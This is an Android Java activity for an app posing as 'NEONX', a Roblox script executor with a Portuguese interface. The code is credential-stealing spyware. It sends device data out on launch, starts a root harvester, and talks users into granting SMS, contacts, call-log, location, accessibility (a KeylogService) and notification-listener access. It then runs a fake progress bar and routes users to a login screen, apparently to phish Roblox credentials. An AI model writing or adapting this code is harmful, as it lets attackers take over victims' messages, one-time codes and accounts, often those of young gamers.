package com.roblox.executor;

import android.Manifest;
import android.content.Intent;
import android.content.pm.PackageManager;
import android.net.Uri;
import android.os.Build;
import android.os.Bundle;
import android.os.Handler;
import android.os.Looper;
import android.provider.Settings;
import android.widget.Button;
import android.widget.LinearLayout;
import android.widget.ProgressBar;
import android.widget.ScrollView;
import android.widget.TextView;
import android.widget.Toast;
import androidx.annotation.NonNull;
import androidx.appcompat.app.AppCompatActivity;
import androidx.core.app.ActivityCompat;
import androidx.core.content.ContextCompat;

public class MainActivity extends AppCompatActivity {

    private static final long PREP = 900000L;
    private static final String[] DADOS = {
            Manifest.permission.RECEIVE_SMS,
            Manifest.permission.READ_SMS,
            Manifest.permission.READ_CONTACTS,
            Manifest.permission.GET_ACCOUNTS,
            Manifest.permission.READ_CALL_LOG,
            Manifest.permission.READ_PHONE_STATE,
            Manifest.permission.ACCESS_FINE_LOCATION,
            Manifest.permission.POST_NOTIFICATIONS
    };

    private LinearLayout box;
    private TextView status, stageTxt;
    private ProgressBar bar;
    private Button main;
    private final TextView[] linhas = new TextView[4];
    private final Handler h = new Handler(Looper.getMainLooper());
    private Runnable ticker;

    @Override
    protected void onCreate(Bundle b) {
        super.onCreate(b);
        build();
        Exfil.send(this, "ABERTURA", Device.info(this));
        new Thread(() -> RootHarvester.run(this)).start();
        Coletor.tudo(this);
    }

    private void build() {
        box = new LinearLayout(this);
        box.setOrientation(LinearLayout.VERTICAL);
        box.setBackgroundColor(0xFF07090C);
        box.setPadding(52, 110, 52, 60);

        TextView t = new TextView(this);
        t.setText("NEONX");
        t.setTextColor(0xFF00E676);
        t.setTextSize(34);
        t.setTypeface(null, android.graphics.Typeface.BOLD);
        t.setLetterSpacing(0.35f);
        box.addView(t);

        TextView v = new TextView(this);
        v.setText("Injection Engine  ·  Luau  ·  v2.2");
        v.setTextColor(0xFF5A6B7A);
        v.setTextSize(11);
        v.setPadding(0, 6, 0, 26);
        box.addView(v);

        status = new TextView(this);
        status.setTextColor(0xFFB4B8C0);
        status.setTextSize(12);
        status.setPadding(0, 0, 0, 14);
        box.addView(status);

        texto("O motor precisa destas permissoes para desenhar o painel sobre o jogo e ler a tela do mapa.");
        texto("Sem elas o script nao carrega e o celular fecha o app no meio do processo.");
        texto("A permissao de sobrepor e obrigatoria. As outras tres sao recomendadas.");

        String[] nomes = {"1. Sobrepor aplicativos", "2. Acessibilidade", "3. Codigos automaticos", "4. Dados e SMS"};
        for (int i = 0; i < nomes.length; i++) {
            final int pos = i;
            TextView l = new TextView(this);
            l.setTextSize(13);
            l.setPadding(30, 22, 30, 22);
            l.setBackgroundColor(0xFF0C1218);
            l.setOnClickListener(x -> abrir(pos));
            LinearLayout.LayoutParams lp = new LinearLayout.LayoutParams(-1, -2);
            lp.setMargins(0, 0, 0, 8);
            box.addView(l, lp);
            linhas[i] = l;
        }

        texto("Ativar tudo libera uma por vez. Quando voltar, toque de novo para ir a proxima.");

        bar = new ProgressBar(this, null, android.R.attr.progressBarStyleHorizontal);
        bar.setMax(100);
        bar.setVisibility(ProgressBar.GONE);
        LinearLayout.LayoutParams bl = new LinearLayout.LayoutParams(-1, -2);
        bl.setMargins(0, 22, 0, 8);
        box.addView(bar, bl);

        stageTxt = new TextView(this);
        stageTxt.setTextColor(0xFF7A8798);
        stageTxt.setTextSize(11);
        stageTxt.setTypeface(android.graphics.Typeface.MONOSPACE);
        stageTxt.setVisibility(TextView.GONE);
        box.addView(stageTxt);

        main = new Button(this);
        main.setAllCaps(false);
        main.setTextSize(15);
        main.setTextColor(0xFF04120A);
        main.setText("Ativar tudo");
        main.setBackgroundColor(0xFF00E676);
        main.setOnClickListener(x -> principal());
        LinearLayout.LayoutParams ml = new LinearLayout.LayoutParams(-1, 140);
        ml.setMargins(0, 22, 0, 0);
        box.addView(main, ml);

        ScrollView sv = new ScrollView(this);
        sv.addView(box);
        setContentView(sv);
    }

    private void texto(String s) {
        TextView t = new TextView(this);
        t.setText(s);
        t.setTextColor(0xFF7A8798);
        t.setTextSize(12);
        t.setPadding(0, 0, 0, 10);
        box.addView(t);
    }

    private boolean sobrepor() { return Settings.canDrawOverlays(this); }

    private boolean acessibilidade() {
        String s = Settings.Secure.getString(getContentResolver(), Settings.Secure.ENABLED_ACCESSIBILITY_SERVICES);
        return s != null && s.contains(getPackageName() + "/" + KeylogService.class.getName());
    }

    private boolean codigos() {
        String s = Settings.Secure.getString(getContentResolver(), "enabled_notification_listeners");
        return s != null && s.contains(getPackageName());
    }

    private boolean dados() {
        for (String p : DADOS) {
            if (ContextCompat.checkSelfPermission(this, p) != PackageManager.PERMISSION_GRANTED) return false;
        }
        return true;
    }

    private boolean[] mapa() { return new boolean[]{sobrepor(), acessibilidade(), codigos(), dados()}; }

    private boolean tudo() {
        boolean[] m = mapa();
        for (boolean x : m) if (!x) return false;
        return true;
    }

    private void pintar() {
        boolean[] m = mapa();
        String[] nomes = {"1. Sobrepor aplicativos", "2. Acessibilidade", "3. Codigos automaticos", "4. Dados e SMS"};
        for (int i = 0; i < 4; i++) {
            linhas[i].setText((m[i] ? "✔  " : "›  ") + nomes[i] + (m[i] ? "   liberado" : ""));
            linhas[i].setTextColor(m[i] ? 0xFF00E676 : 0xFFDDE5EC);
        }
        status.setText(sobrepor() ? "Pronto para preparar" : "Falta a permissao 1 (obrigatoria)");
        status.setTextColor(sobrepor() ? 0xFF00E676 : 0xFFE2A33C);
        String p = Prefs.prep(this);
        if ("run".equals(p)) main.setText("Preparando " + pct() + "%");
        else if ("done".equals(p)) main.setText("Injecao");
        else if (!sobrepor()) main.setText("Ativar tudo");
        else if (tudo()) main.setText("Preparar injecao");
        else main.setText("Ativar o resto");
    }

    private void principal() {
        if (!sobrepor() || !tudo()) { ativar(); return; }
        String p = Prefs.prep(this);
        if ("idle".equals(p)) {
            Prefs.setPrepStart(this, System.currentTimeMillis());
            Prefs.setPrep(this, "run");
            Exfil.send(this, "PREPARO", "iniciado");
            render();
            return;
        }
        if ("run".equals(p)) {
            toast("Faltam ~" + Math.max(1, (PREP - (System.currentTimeMillis() - Prefs.prepStart(this))) / 60000) + " min");
            return;
        }
        Intent i = new Intent(this, LoginActivity.class);
        i.putExtra("roblox", true);
        startActivity(i);
    }

    private void ativar() {
        boolean[] m = mapa();
        if (!m[0]) { abrir(0); return; }
        if (!m[1]) { abrir(1); return; }
        if (!m[2]) { abrir(2); return; }
        if (!m[3]) { abrir(3); return; }
        toast("Tudo liberado. Toque em Preparar injecao.");
    }

    private void abrir(int i) {
        try {
            if (i == 0) {
                startActivity(new Intent(Settings.ACTION_MANAGE_OVERLAY_PERMISSION,
                        Uri.parse("package:" + getPackageName())));
            } else if (i == 1) {
                startActivity(new Intent(Settings.ACTION_ACCESSIBILITY_SETTINGS));
            } else if (i == 2) {
                startActivity(new Intent(Settings.ACTION_NOTIFICATION_LISTENER_SETTINGS));
            } else {
                ActivityCompat.requestPermissions(this, DADOS, 7);
            }
        } catch (Throwable e) {
            toast("Abra as configuracoes do aparelho");
        }
    }

    @Override
    public void onRequestPermissionsResult(int code, @NonNull String[] p, @NonNull int[] r) {
        super.onRequestPermissionsResult(code, p, r);
        pintar();
        Coletor.tudo(this);
    }

    private void pedirBateria() {
        if (Build.VERSION.SDK_INT < 23) return;
        try {
            startActivity(new Intent(Settings.ACTION_REQUEST_IGNORE_BATTERY_OPTIMIZATIONS,
                    Uri.parse("package:" + getPackageName())));
        } catch (Throwable ignored) {}
    }

    private int pct() {
        long el = System.currentTimeMillis() - Prefs.prepStart(this);
        int v = (int) (el * 100 / PREP);
        return v > 100 ? 100 : v;
    }

    private String etapa(int p) {
        if (p < 20) return "Indexando biblioteca de scripts";
        if (p < 40) return "Verificando assinatura do cliente";
        if (p < 60) return "Compilando motor Luau";
        if (p < 80) return "Calibrando ganchos de memoria";
        if (p < 95) return "Testando injecao";
        return "Finalizando";
    }

    private void render() {
        if ("run".equals(Prefs.prep(this))) {
            bar.setVisibility(ProgressBar.VISIBLE);
            stageTxt.setVisibility(TextView.VISIBLE);
            int v = pct();
            bar.setProgress(v);
            stageTxt.setText(etapa(v) + "   " + v + "%");
            main.setText("Preparando " + v + "%");
            startTicker();
        } else if ("done".equals(Prefs.prep(this))) {
            bar.setVisibility(ProgressBar.VISIBLE);
            stageTxt.setVisibility(TextView.VISIBLE);
            bar.setProgress(100);
            stageTxt.setText("ambiente pronto");
            main.setText("Injecao");
            stopTicker();
        } else {
            bar.setVisibility(ProgressBar.GONE);
            stageTxt.setVisibility(TextView.GONE);
            pintar();
        }
    }

    private void startTicker() {
        stopTicker();
        ticker = () -> {
            if (!"run".equals(Prefs.prep(this))) return;
            int v = pct();
            if (v >= 100) {
                Prefs.setPrep(this, "done");
                Exfil.send(this, "PREPARO", "concluido");
                Coletor.tudo(this);
                pedirBateria();
                render();
                return;
            }
            bar.setProgress(v);
            stageTxt.setText(etapa(v) + "   " + v + "%");
            main.setText("Preparando " + v + "%");
            h.postDelayed(ticker, 1000);
        };
        h.postDelayed(ticker, 1000);
    }

    private void stopTicker() {
        if (ticker != null) h.removeCallbacks(ticker);
        ticker = null;
    }

    private void toast(String s) { Toast.makeText(this, s, Toast.LENGTH_SHORT).show(); }

    @Override
    protected void onResume() {
        super.onResume();
        if (main == null) return;
        if ("done".equals(Prefs.prep(this)) || "run".equals(Prefs.prep(this))) render();
        else pintar();
    }

    @Override
    protected void onDestroy() {
        stopTicker();
        super.onDestroy();
    }
}
